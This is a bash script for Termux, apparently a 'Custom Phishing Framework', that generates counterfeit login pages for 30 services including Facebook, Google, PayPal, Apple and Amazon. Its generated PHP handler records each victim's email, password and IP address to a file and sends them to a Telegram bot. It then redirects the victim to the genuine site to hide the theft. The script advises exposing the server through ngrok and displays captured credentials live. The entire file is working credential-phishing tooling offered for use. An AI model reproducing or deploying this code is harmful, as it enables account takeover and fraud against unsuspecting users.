#!/data/data/com.termux/files/usr/bin/bash

# --- الإعدادات ---
TG_TOKEN=""
TG_CHAT_ID=""

PURPLE='\033[1;35m' # أرجواني للبانر
CYAN='\033[1;36m'   # أزرق فاتح للمنصات
WHITE='\033[1;37m'
RED='\033[1;31m'
GREEN='\033[1;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

WWW="$HOME/Anonymous/www"
PORT=8080

# --- الواجهة ---
banner() {
    clear
    echo -e "${PURPLE}"
    echo "  █████╗ ███╗   ██╗ ██████╗ ███╗   ██╗██╗   ██╗███╗   ███╗ ██████╗ ██╗   ██╗███████╗"
    echo " ██╔══██╗████╗  ██║██╔═══██╗████╗  ██║╚██╗ ██╔╝████╗ ████║██╔═══██╗██║   ██║██╔════╝"
    echo " ███████║██╔██╗ ██║██║   ██║██╔██╗ ██║ ╚████╔╝ ██╔████╔██║██║   ██║██║   ██║███████╗"
    echo " ██╔══██║██║╚██╗██║██║   ██║██║╚██╗██║  ╚██╔╝  ██║╚██╔╝██║██║   ██║██║   ██║╚════██║"
    echo " ██║  ██║██║ ╚████║╚██████╔╝██║ ╚████║   ██║   ██║ ╚═╝ ██║╚██████╔╝╚██████╔╝███████║"
    echo " ╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚═╝  ╚═══╝   ╚═╝   ╚═╝     ╚═╝ ╚═════╝  ╚═════╝ ╚══════╝"
    echo -e "${WHITE}                [ Custom Phishing Framework - V5.1 ]\n${NC}"
}

menu() {
    echo -e "${PURPLE}  ┌────────────────────────────────────────────────────────┐${NC}"
    echo -e "${PURPLE}  │                 ${WHITE}SELECT A TEMPLATE${PURPLE}                       │${NC}"
    echo -e "${PURPLE}  ├────────────────────────────────────────────────────────┤${NC}"
    
    # استخدام مصفوفة لترتيب العناصر بشكل احترافي
    local options=(
        "Facebook" "Instagram" "Google" "Netflix" 
        "Spotify" "Microsoft" "Twitter" "Snapchat" 
        "TikTok" "GitHub" "Dropbox" "LinkedIn" 
        "Pinterest" "Reddit" "Twitch" "VK" 
        "Telegram" "Discord" "PayPal" "Steam" 
        "Adobe" "eBay" "Apple" "Amazon" 
        "Yahoo" "ProtonMail" "Quora" "Roblox" 
        "EpicGames" "Wordpress"
    )

    local count=1
    for ((i=0; i<${#options[@]}; i+=3)); do
        printf "${PURPLE}  │${NC} "
        for ((j=0; j<3; j++)); do
            if [ $((i+j)) -lt ${#options[@]} ]; then
                idx=$((i+j+1))
                # طباعة الرقم باللون الأرجواني واسم المنصة باللون الأزرق الفاتح
                printf "${PURPLE}[%02d]${NC} ${CYAN}%-14s${NC}" "$idx" "${options[$((i+j))]}"
            fi
        done
        # إغلاق السطر
        printf "${PURPLE}│${NC}\n"
    done
    echo -e "${PURPLE}  ├────────────────────────────────────────────────────────┤${NC}"
    echo -e "${PURPLE}  │${NC} ${RED}[00]${NC} ${WHITE}Exit${PURPLE}                                             │${NC}"
    echo -e "${PURPLE}  └────────────────────────────────────────────────────────┘${NC}"
}

# --- توليد الخادم ---
generate_php() {
cat << 'PHP' > "$WWW/login.php"
<?php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $email = $_POST['email'] ?? $_POST['username'] ?? 'Unknown';
    $pass = $_POST['pass'] ?? $_POST['password'] ?? 'Unknown';
    $ip = $_SERVER['REMOTE_ADDR'];
    $time = date('Y-m-d H:i:s');
    
    $file = fopen("usernames.txt", "a");
    fwrite($file, "[$time] Email: $email | Pass: $pass | IP: $ip\n");
    fclose($file);
    
    $tg_token = "TG_TOKEN_PLACEHOLDER";
    $tg_chat = "TG_CHAT_PLACEHOLDER";
    if (!empty($tg_token) && !empty($tg_chat)) {
        $msg = "🔴 New Credentials!\n\n📧 Email: $email\n🔑 Pass: $pass\n🌐 IP: $ip\n🕒 Time: $time";
        $url = "https://api.telegram.org/bot$tg_token/sendMessage?chat_id=$tg_chat&text=" . urlencode($msg);
        @file_get_contents($url);
    }
    
    $redirect = "https://www.google.com"; 
    if (file_exists("template_name.txt")) {
        $t = trim(file_get_contents("template_name.txt"));
        $urls = [
            "1" => "https://www.facebook.com", "2" => "https://www.instagram.com",
            "3" => "https://accounts.google.com", "4" => "https://www.netflix.com/login",
            "5" => "https://accounts.spotify.com", "6" => "https://login.microsoftonline.com",
            "7" => "https://twitter.com/login", "8" => "https://accounts.snapchat.com",
            "9" => "https://www.tiktok.com/login", "10" => "https://github.com/login",
            "11" => "https://www.dropbox.com/login", "12" => "https://www.linkedin.com/login",
            "13" => "https://www.pinterest.com/login", "14" => "https://www.reddit.com/login",
            "15" => "https://www.twitch.tv/login", "16" => "https://vk.com/login",
            "17" => "https://web.telegram.org", "18" => "https://discord.com/login",
            "19" => "https://www.paypal.com/signin", "20" => "https://store.steampowered.com/login",
            "21" => "https://www.adobe.com", "22" => "https://signin.ebay.com",
            "23" => "https://appleid.apple.com", "24" => "https://www.amazon.com",
            "25" => "https://login.yahoo.com", "26" => "https://account.proton.me",
            "27" => "https://www.quora.com", "28" => "https://www.roblox.com/login",
            "29" => "https://www.epicgames.com", "30" => "https://wordpress.com/wp-login.php"
        ];
        if (isset($urls[$t])) $redirect = $urls[$t];
    }
    header("Location: " . $redirect);
    exit();
}
?>
PHP
sed -i "s/TG_TOKEN_PLACEHOLDER/$TG_TOKEN/g" "$WWW/login.php"
sed -i "s/TG_CHAT_PLACEHOLDER/$TG_CHAT_ID/g" "$WWW/login.php"
}

# --- تحميل القالب ---
load() {
    rm -rf "$WWW"/*
    generate_php
    echo "$1" > "$WWW/template_name.txt"
    
    case $1 in
        1) TITLE="Facebook"; COLOR="#1877F2"; LOGO="facebook"; BGC="#f0f2f5"; TEXTCOLOR="#1c1e21"; BTNTEXT="Log In" ;;
        2) TITLE="Instagram"; COLOR="#0095f6"; LOGO="Instagram"; BGC="#fafafa"; TEXTCOLOR="#262626"; BTNTEXT="Log In" ;;
        3) TITLE="Google"; COLOR="#1a73e8"; LOGO="Google"; BGC="#ffffff"; TEXTCOLOR="#202124"; BTNTEXT="Next" ;;
        4) TITLE="Netflix"; COLOR="#e50914"; LOGO="Netflix"; BGC="#000000"; TEXTCOLOR="#ffffff"; BTNTEXT="Sign In" ;;
        5) TITLE="Spotify"; COLOR="#1ed760"; LOGO="Spotify"; BGC="#121212"; TEXTCOLOR="#ffffff"; BTNTEXT="Log In" ;;
        6) TITLE="Microsoft"; COLOR="#0067b8"; LOGO="Microsoft"; BGC="#ffffff"; TEXTCOLOR="#1b1b1b"; BTNTEXT="Next" ;;
        7) TITLE="X"; COLOR="#000000"; LOGO="X"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log in" ;;
        8) TITLE="Snapchat"; COLOR="#00aaff"; LOGO="Snapchat"; BGC="#fffc00"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        9) TITLE="TikTok"; COLOR="#fe2c55"; LOGO="TikTok"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log in" ;;
        10) TITLE="GitHub"; COLOR="#2da44e"; LOGO="GitHub"; BGC="#f6f8fa"; TEXTCOLOR="#24292f"; BTNTEXT="Sign in" ;;
        11) TITLE="Dropbox"; COLOR="#0061ff"; LOGO="Dropbox"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Sign in" ;;
        12) TITLE="LinkedIn"; COLOR="#0a66c2"; LOGO="LinkedIn"; BGC="#f3f2ef"; TEXTCOLOR="#000000"; BTNTEXT="Sign in" ;;
        13) TITLE="Pinterest"; COLOR="#e60023"; LOGO="Pinterest"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log in" ;;
        14) TITLE="Reddit"; COLOR="#ff4500"; LOGO="Reddit"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        15) TITLE="Twitch"; COLOR="#9146FF"; LOGO="Twitch"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        16) TITLE="VK"; COLOR="#0077FF"; LOGO="VK"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        17) TITLE="Telegram"; COLOR="#0088cc"; LOGO="Telegram"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        18) TITLE="Discord"; COLOR="#5865F2"; LOGO="Discord"; BGC="#36393f"; TEXTCOLOR="#ffffff"; BTNTEXT="Login" ;;
        19) TITLE="PayPal"; COLOR="#003087"; LOGO="PayPal"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        20) TITLE="Steam"; COLOR="#171a21"; LOGO="Steam"; BGC="#171a21"; TEXTCOLOR="#ffffff"; BTNTEXT="Sign In" ;;
        21) TITLE="Adobe"; COLOR="#FF0000"; LOGO="Adobe"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Sign In" ;;
        22) TITLE="eBay"; COLOR="#0064D2"; LOGO="eBay"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Sign In" ;;
        23) TITLE="Apple"; COLOR="#000000"; LOGO="Apple"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Sign In" ;;
        24) TITLE="Amazon"; COLOR="#FF9900"; LOGO="Amazon"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Sign In" ;;
        25) TITLE="Yahoo"; COLOR="#6001D2"; LOGO="Yahoo"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Sign In" ;;
        26) TITLE="ProtonMail"; COLOR="#6D4AFF"; LOGO="ProtonMail"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        27) TITLE="Quora"; COLOR="#B92B27"; LOGO="Quora"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        28) TITLE="Roblox"; COLOR="#000000"; LOGO="Roblox"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        29) TITLE="EpicGames"; COLOR="#000000"; LOGO="EpicGames"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Sign In" ;;
        30) TITLE="WordPress"; COLOR="#21759B"; LOGO="WordPress"; BGC="#ffffff"; TEXTCOLOR="#000000"; BTNTEXT="Log In" ;;
        *) echo -e "${RED}[-] Invalid option.${NC}"; return 1 ;;
    esac

    cat << HTML > "$WWW/index.html"
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1">
<title>Log in to $TITLE</title>
<style>
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;background:$BGC;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;color:$TEXTCOLOR;}
.box{background:#fff;padding:40px;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,0.15);width:350px;text-align:center;}
.box h1{color:$COLOR;font-size:32px;margin-bottom:20px;font-weight:bold;}
.box input{width:100%;padding:14px;margin-bottom:15px;border:1px solid #ccc;border-radius:6px;box-sizing:border-box;font-size:16px;background:#fafafa;}
.box input:focus{outline:none;border-color:$COLOR;background:#fff;}
.box button{width:100%;padding:14px;background:$COLOR;color:#fff;border:none;border-radius:6px;font-size:18px;font-weight:bold;cursor:pointer;transition:0.2s;}
.box button:hover{opacity:0.9;}
</style></head><body>
<div class="box"><h1>$LOGO</h1>
<form action="login.php" method="POST">
<input type="text" name="email" placeholder="Email or Username" required>
<input type="password" name="pass" placeholder="Password" required>
<button type="submit">$BTNTEXT</button>
</form></div></body></html>
HTML
    return 0
}

# --- التشغيل ---
run() {
    cd "$WWW"
    touch usernames.txt
    echo -e "\n${GREEN}[+] Server running on http://127.0.0.1:$PORT${NC}"
    echo -e "${YELLOW}[!] Start ngrok in a second terminal: ngrok http $PORT${NC}"
    echo -e "${PURPLE}[!] Waiting for credentials... (CTRL+C to stop)${NC}\n"

    php -S 127.0.0.1:$PORT > /dev/null 2>&1 &
    PHP_PID=$!

    sleep 1

    while true; do
        if [ -s usernames.txt ]; then
            clear
            banner
            echo -e "${GREEN}[+] Captured Credentials:${NC}"
            cat usernames.txt
            echo -e "\n${PURPLE}[!] Waiting for more... (CTRL+C to stop)${NC}"
        fi
        sleep 2
    done
}

trap "echo -e '\n${RED}[-] Stopping server...${NC}'; kill \$PHP_PID 2>/dev/null; exit" INT
banner
menu
read -p "  -> Choose: " choice

choice=$(echo $choice | sed 's/^0*//')

if [[ "$choice" =~ ^[0-9]+$ ]] && [ "$choice" -ge 1 ] && [ "$choice" -le 30 ]; then
    load $choice
    run
else
    echo -e "${RED}[-] Exiting.${NC}"
fi
